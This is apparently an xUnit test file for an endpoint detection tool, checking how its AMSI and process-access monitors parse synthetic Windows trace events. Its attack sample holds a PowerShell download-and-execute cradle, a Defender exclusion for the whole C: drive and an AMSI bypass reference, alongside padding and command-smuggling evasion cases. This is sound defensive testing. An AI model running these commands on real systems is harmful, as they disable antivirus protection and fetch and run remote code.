using System.Reflection;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Text;
using BruceEDR.Core;
using BruceEDR.Monitoring;
using Microsoft.Diagnostics.Tracing;
using Microsoft.Diagnostics.Tracing.Parsers;
using Xunit;
using static BruceEDR.Tests.FirstInstallScoreTests;

namespace BruceEDR.Tests;

/// <summary>
/// The AMSI and process-access monitors on event records in the layout Windows registers, read by the event library's own parser and
/// handed to the monitors' own handlers. No trace session is opened, so no elevation is needed. The monitors were untested up to
/// here, which is how the AMSI one could take a script's file name for its text.
/// </summary>
public sealed class LiveEventRecordTests
{
    private const BindingFlags Any = BindingFlags.NonPublic | BindingFlags.Public | BindingFlags.Instance | BindingFlags.Static;
    private static readonly Guid Amsi = new("2A576B87-09A7-520E-C21A-4942F0271D67");
    private static readonly Guid Audit = new("E02A841C-75A3-4FA7-AFC8-AE09CF9B7F23");

    private static FieldInfo Field(Type t, string name)
    {
        for (Type? x = t; x is not null; x = x.BaseType)
            if (x.GetField(name, Any | BindingFlags.DeclaredOnly) is { } f) return f;
        throw new MissingFieldException(t.Name, name);
    }

    private static readonly object Source = MakeSource();
    private static object MakeSource()
    {
        var s = RuntimeHelpers.GetUninitializedObject(typeof(ETWTraceEventSource));
        GC.SuppressFinalize(s);
        var names = Field(s.GetType(), "processNameForID");
        names.SetValue(s, Activator.CreateInstance(names.FieldType));
        Field(s.GetType(), "_QPCFreq").SetValue(s, 10_000_000L);
        Field(s.GetType(), "_syncTimeQPC").SetValue(s, 1_000L);
        Field(s.GetType(), "_syncTimeUTC").SetValue(s, new DateTime(2026, 12, 23, 12, 0, 0, DateTimeKind.Utc));
        return s;
    }

    /// <summary>One event record in unmanaged memory, decoded the way a live session decodes it (RegisteredTraceEventParser.TryLookupWorker).</summary>
    private static TraceEvent Event(Guid provider, ushort id, byte version, int pid, byte[] payload, byte opcode = 0)
    {
        IntPtr user = Marshal.AllocHGlobal(Math.Max(1, payload.Length));
        Marshal.Copy(payload, 0, user, payload.Length);
        IntPtr rec = Marshal.AllocHGlobal(112);
        Marshal.Copy(new byte[112], 0, rec, 112);
        Marshal.WriteInt16(rec, 0, (short)Math.Min(short.MaxValue, 80 + payload.Length));
        Marshal.WriteInt16(rec, 4, 0x40);                    // 64-bit header
        Marshal.WriteInt32(rec, 8, 1);
        Marshal.WriteInt32(rec, 12, pid);
        Marshal.WriteInt64(rec, 16, 2_000);
        Marshal.Copy(provider.ToByteArray(), 0, rec + 24, 16);
        Marshal.WriteInt16(rec, 40, (short)id);
        Marshal.WriteByte(rec, 42, version);
        Marshal.WriteByte(rec, 44, 4);
        Marshal.WriteByte(rec, 45, opcode);
        Marshal.WriteInt16(rec, 86, unchecked((short)(ushort)payload.Length));
        Marshal.WriteIntPtr(rec, 96, user);

        var unhandled = RuntimeHelpers.GetUninitializedObject(typeof(TraceEvent).Assembly.GetType("Microsoft.Diagnostics.Tracing.UnhandledTraceEvent", true)!);
        GC.SuppressFinalize(unhandled);
        Field(unhandled.GetType(), "eventRecord").SetValue(unhandled, rec);
        var data = (TraceEvent?)typeof(RegisteredTraceEventParser).GetMethod("TryLookupWorker", Any)!.Invoke(null, new object?[] { unhandled, null });
        Assert.NotNull(data);   // null when Windows has no such event registered
        Field(data!.GetType(), "eventRecord").SetValue(data, rec);
        Field(data.GetType(), "userData").SetValue(data, user);
        Field(data.GetType(), "traceEventSource").SetValue(data, Source);
        return data;
    }

    private static byte[] Pack(params object[] fields)
    {
        using var ms = new MemoryStream();
        using var w = new BinaryWriter(ms);
        foreach (var f in fields)
            switch (f)
            {
                case ulong u: w.Write(u); break;
                case uint u: w.Write(u); break;
                case byte b: w.Write(b); break;
                case ushort s: w.Write(s); break;
                case byte[] b: w.Write(b); break;
                case string s: w.Write(Encoding.Unicode.GetBytes(s)); w.Write((ushort)0); break;
                default: throw new ArgumentException(f.GetType().Name);
            }
        return ms.ToArray();
    }

    private static byte[] AmsiPayload(byte version, string app, string contentName, byte[] content)
    {
        // Windows hands over the first 32,768 bytes and says how long the whole was.
        byte[] cut = content.Length > 32768 ? content[..32768] : content;
        var p = new List<object> { 1ul, (byte)1, 1u, app, contentName, (uint)cut.Length, (uint)content.Length, cut, new byte[32], 0u };
        if (version >= 1) p.Add(new byte[32]);
        return Pack(p.ToArray());
    }

    private const string PsApp = @"PowerShell_C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe_10.0.26100.1";
    private const string Ps = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    private const string Attack = "$m = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')\r\nAdd-MpPreference -ExclusionPath C:\\\r\n" +
                                  "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')\r\n";

    // A backup script behind a comment in Chinese, Russian and Greek.
    private static readonly string[] OtherAlphabets =
    {
        "# " + new string('\u5907', 110) + "\r\nCopy-Item $source D:\\Backup -Recurse\r\n",
        "# \u0421\u043a\u0440\u0438\u043f\u0442 \u0440\u0435\u0437\u0435\u0440\u0432\u043d\u043e\u0433\u043e \u043a\u043e\u043f\u0438\u0440\u043e\u0432\u0430\u043d\u0438\u044f\r\nCopy-Item $source D:\\Backup -Recurse\r\n",
        "# \u0391\u03bd\u03c4\u03af\u03b3\u03c1\u03b1\u03c6\u03b1 \u03b1\u03c3\u03c6\u03b1\u03bb\u03b5\u03af\u03b1\u03c2\r\nCopy-Item $source D:\\Backup -Recurse\r\n",
    };

    /// <summary>What the monitor makes of one scan event.</summary>
    private static List<Signal> Scan(byte version, string app, string contentName, byte[] content)
    {
        var seen = new List<Signal>();
        using var monitor = new AmsiMonitor(seen.Add, new Logger());
        monitor.OnEvent(Event(Amsi, 1101, version, 4242, AmsiPayload(version, app, contentName, content)));
        return seen;
    }

    private static string Read(string script) => Assert.Single(Scan(1, PsApp, "", Encoding.Unicode.GetBytes(script))).ScriptText!;

    /// <summary>The score of a trusted PowerShell that runs these scripts, as the engine sees them through the monitor.</summary>
    private static int ScoreOf(params string[] scripts)
    {
        var s = new Sim(Neutral);
        s.Start(6100, 700, "powershell.exe", Ps, SignedAdmin("Microsoft Windows", Ps), "powershell.exe -File x.ps1", trusted: true);
        foreach (string script in scripts) s.Script(6100, Read(script));
        return s.Score(6100);
    }

    [Theory]
    [InlineData(0, @"C:\Lab\x.ps1")]
    [InlineData(1, @"C:\Lab\x.ps1")]
    [InlineData(0, "")]     // typed, sent with -EncodedCommand or built in memory
    [InlineData(1, "")]
    public void The_monitor_reads_the_script_and_not_its_file_name(byte version, string contentName)
    {
        var signal = Assert.Single(Scan(version, PsApp, contentName, Encoding.Unicode.GetBytes(Attack)));
        Assert.Equal(Attack.Replace("\r\n", "\n"), signal.ScriptText!.Replace("\r\n", "\n"));
        Assert.Contains("app=PowerShell", signal.Detail);
        Assert.Equal(contentName.Length > 0, signal.Detail!.Contains("content=" + contentName) && contentName.Length > 0);
        Assert.True(ScoreOf(Attack) >= 110, "the script alone reaches the contain verdict, whatever the discount");
    }

    [Fact]
    public void A_record_that_does_not_hold_what_it_says_is_refused()
    {
        byte[] whole = AmsiPayload(1, PsApp, "x", Encoding.Unicode.GetBytes(Attack));
        Assert.True(AmsiMonitor.TryReadScan(whole, 8, out _, out string name, out byte[] content));
        Assert.Equal(("x", Attack), (name, Encoding.Unicode.GetString(content)));

        int end = whole.Length - 32 - 4 - 32;   // where the content ends
        for (int cut = 0; cut < end; cut++)
            Assert.False(AmsiMonitor.TryReadScan(whole.AsSpan(0, cut), 8, out _, out _, out _), $"cut at {cut}");

        byte[] lying = Pack(1ul, (byte)1, 1u, PsApp, "", uint.MaxValue, 8u, new byte[8]);
        Assert.False(AmsiMonitor.TryReadScan(lying, 8, out _, out _, out _));
    }

    [Fact]
    public void A_payload_behind_a_long_comment_or_another_alphabet_is_still_read()
    {
        string pad = string.Concat(Enumerable.Repeat("# This module sets up the printers for the office on the second floor.\r\n", 130));
        Assert.True(pad.Length > 8192);
        Assert.True(ScoreOf(pad + Attack) >= 110);
        foreach (string comment in OtherAlphabets) Assert.True(ScoreOf(comment + Attack) >= 110, comment);

        // U+5A4D is stored as the bytes "MZ", with which a program file begins.
        Assert.True(ScoreOf("\u5A4D\r\n" + Attack) >= 110);
    }

    [Fact]
    public void Ordinary_scripts_in_other_alphabets_score_nothing() => Assert.Equal(0, ScoreOf(OtherAlphabets));

    [Fact]
    public void Text_in_eight_bits_is_read_as_such()
        => Assert.Equal("WScript.Echo 1", Assert.Single(Scan(1, "VBScript", "", "WScript.Echo 1"u8.ToArray())).ScriptText);

    [Fact]
    public void A_program_file_is_not_a_script()
        => Assert.Empty(Scan(1, "DotNet", "", File.ReadAllBytes(typeof(AmsiMonitor).Assembly.Location)));

    /// <summary>The shape of the text Windows PowerShell generates when it loads one of Windows' own CIM modules, such as NetTCPIP.</summary>
    [Fact]
    public void The_text_PowerShell_generates_for_the_modules_of_Windows_is_not_obfuscated()
    {
        static string Module(string noun)
        {
            var text = new StringBuilder("#requires -version 3.0\r\n\r\ntry { Microsoft.PowerShell.Core\\Set-StrictMode -Off } catch { }\r\n");
            foreach (string verb in new[] { "Get", "Set", "New", "Remove" })
            {
                text.Append($"\r\nfunction {verb}-{noun}\r\n{{\r\n    [CmdletBinding(DefaultParameterSetName='Query (cdxml)', PositionalBinding=$false)]\r\n    param(\r\n");
                foreach (string name in new[] { "InterfaceIndex", "InterfaceAlias", "CimSession", "ThrottleLimit", "AsJob" })
                    text.Append($"\r\n    [Parameter(ParameterSetName='Query (cdxml)', ValueFromPipelineByPropertyName=$true)]\r\n    [ValidateNotNullOrEmpty()]\r\n    [char[]]\r\n    ${{{name}}},\r\n");
                text.Append("\r\n    [switch]\r\n    ${PassThru})\r\n\r\n    # .EXTERNALHELP help.xml; `see the module's page\r\n}\r\n");
            }
            return text.ToString();
        }
        Assert.Equal(0, ScoreOf(Module("NetIPInterface"), Module("NetRoute"), Module("DnsClientCache")));
    }

    private const string Manifest = """
        @{
        GUID="1DA87E53-152B-403E-98DC-74D7B4D63D59"
        Author="Microsoft Corporation"
        Copyright = 'It''s ours'   # a note
        ModuleVersion = "3.1.0.0"
        PowerShellVersion=5.1
        HelpInfoURI = $null
        CmdletsToExport= "Get-Clipboard", "Invoke-RestMethod",
            "Invoke-WebRequest", "Export-Alias", "Invoke-Expression"
        FunctionsToExport= @("Get-FileHash", 'New-Guid')
        PrivateData = @{ PSData = @{ Tags = @() } }
        }
        """;

    /// <summary>PowerShell scans the manifest of every module it loads, and Windows' own name these commands among their exports.</summary>
    [Fact]
    public void A_module_manifest_is_not_a_download_cradle()
        => Assert.Empty(Scan(1, PsApp, @"C:\Windows\System32\x.psd1", Encoding.Unicode.GetBytes(Manifest)));

    [Theory]
    [InlineData("")]
    [InlineData("'text'")]
    [InlineData("@{ a = calc }")]
    [InlineData("@{ a = calc = 'x' }")]
    [InlineData("@{ a =\n calc = 'x' }")]
    [InlineData("@{ a = @( calc = 'x' ) }")]
    [InlineData("@{ a = @( 'b'; calc = 'x' ) }")]
    [InlineData("@{ a = \"$(calc)\" }")]
    [InlineData("@{ a = 'x' }; calc")]
    [InlineData("@{ a = 'x' }\ncalc = 'x'")]
    [InlineData("@{ a = 'x' } | iex")]
    [InlineData("@{ a = & 'calc' }")]
    [InlineData("@{ a = . 'calc' }")]
    [InlineData("@{ a = ( calc ) }")]
    [InlineData("@{ a = { calc } }")]
    [InlineData("@{ a = $x }")]
    [InlineData("@{ a = 7z.exe }")]
    [InlineData("@{ a = 'x\u2019; calc; \u2019y' }")]
    [InlineData("@{ a = @'\n'; calc; '\n'@ }")]
    [InlineData("@{ a = 'x' } # c\u0085\ncalc")]
    [InlineData("@{ a = 1#;b = calc\n }")]
    [InlineData("@{ a = 'x'")]
    public void Anything_that_could_run_a_command_is_still_a_script(string script) => Assert.False(MonitorSupport.IsLiteralTable(script));

    [Theory]
    [InlineData("${e`nv:TEMP}")]
    [InlineData("${a}=1;${b}=2;${c}=3")]
    public void Names_broken_up_with_braces_are_still_obfuscated(string script) => Assert.True(MonitorSupport.LooksObfuscatedScript(script));

    // ---------------------------------------------------------------------------------------------- process access

    private static TraceEvent Open(ushort id, int actor, uint target, uint mask)
        => id == 5 ? Event(Audit, 5, 0, actor, Pack(target, mask, 0u)) : Event(Audit, 6, 0, actor, Pack(target, 4711u, mask, 0u));

    [Theory]
    [InlineData(0xFFFFFFFFu, 700u)]
    [InlineData(0x001FFFFFu, 0u)]              // a pid that names nobody
    public void No_request_a_program_makes_switches_the_monitor_off(uint mask, uint target)
    {
        var seen = new List<Signal>();
        using var monitor = new ProcessAccessMonitor(seen.Add, new Logger());
        for (int i = 0; i < 600; i++) monitor.OnEvent(Open(5, 4000, target, mask));
        Assert.NotEqual(MonitorState.Down, monitor.Health.State);

        seen.Clear();
        monitor.OnEvent(Open(5, 4100, 700, 0x1010));
        Assert.Equal(4100, Assert.Single(seen).Pid);
    }

    [Fact]
    public void The_mask_with_every_bit_set_is_a_request_like_any_other()
    {
        var seen = new List<Signal>();
        using var monitor = new ProcessAccessMonitor(seen.Add, new Logger());
        monitor.OnEvent(Open(5, 4000, 700, 0xFFFFFFFF));
        Assert.Equal(0xFFFFFFFFu, Assert.Single(seen).DesiredAccess);
    }

    [Fact]
    public void Events_without_the_expected_fields_still_end_in_a_visible_gap()
    {
        using var monitor = new ProcessAccessMonitor(_ => { }, new Logger());
        for (int i = 0; i < 256; i++) monitor.OnEvent(Event(Audit, 5, 0, 4000, Array.Empty<byte>()));
        Assert.Equal(MonitorState.Down, monitor.Health.State);
    }

    [Theory]
    [InlineData(0x40u, 0u)]           // THREAD_QUERY_INFORMATION: a monitor reads thread times
    [InlineData(0x4Au, 0u)]           // a profiler reads stacks
    [InlineData(0x10u, 0x2u)]         // THREAD_SET_CONTEXT: an APC or a hijacked thread
    [InlineData(0x001FFFFFu, 0x2u)]
    [InlineData(0x02000000u, 0x2u)]
    public void Rights_to_a_thread_are_read_as_what_they_allow_in_its_process(uint thread, uint process)
    {
        var seen = new List<Signal>();
        using var monitor = new ProcessAccessMonitor(seen.Add, new Logger());
        monitor.OnEvent(Open(6, 4000, 700, thread));
        if (process == 0) Assert.Empty(seen);
        else Assert.Equal(process, Assert.Single(seen).DesiredAccess);

        // The same bits asked of a process keep their meaning.
        seen.Clear();
        monitor.OnEvent(Open(5, 4000, 700, thread));
        Assert.Equal(thread, Assert.Single(seen).DesiredAccess);
    }
}
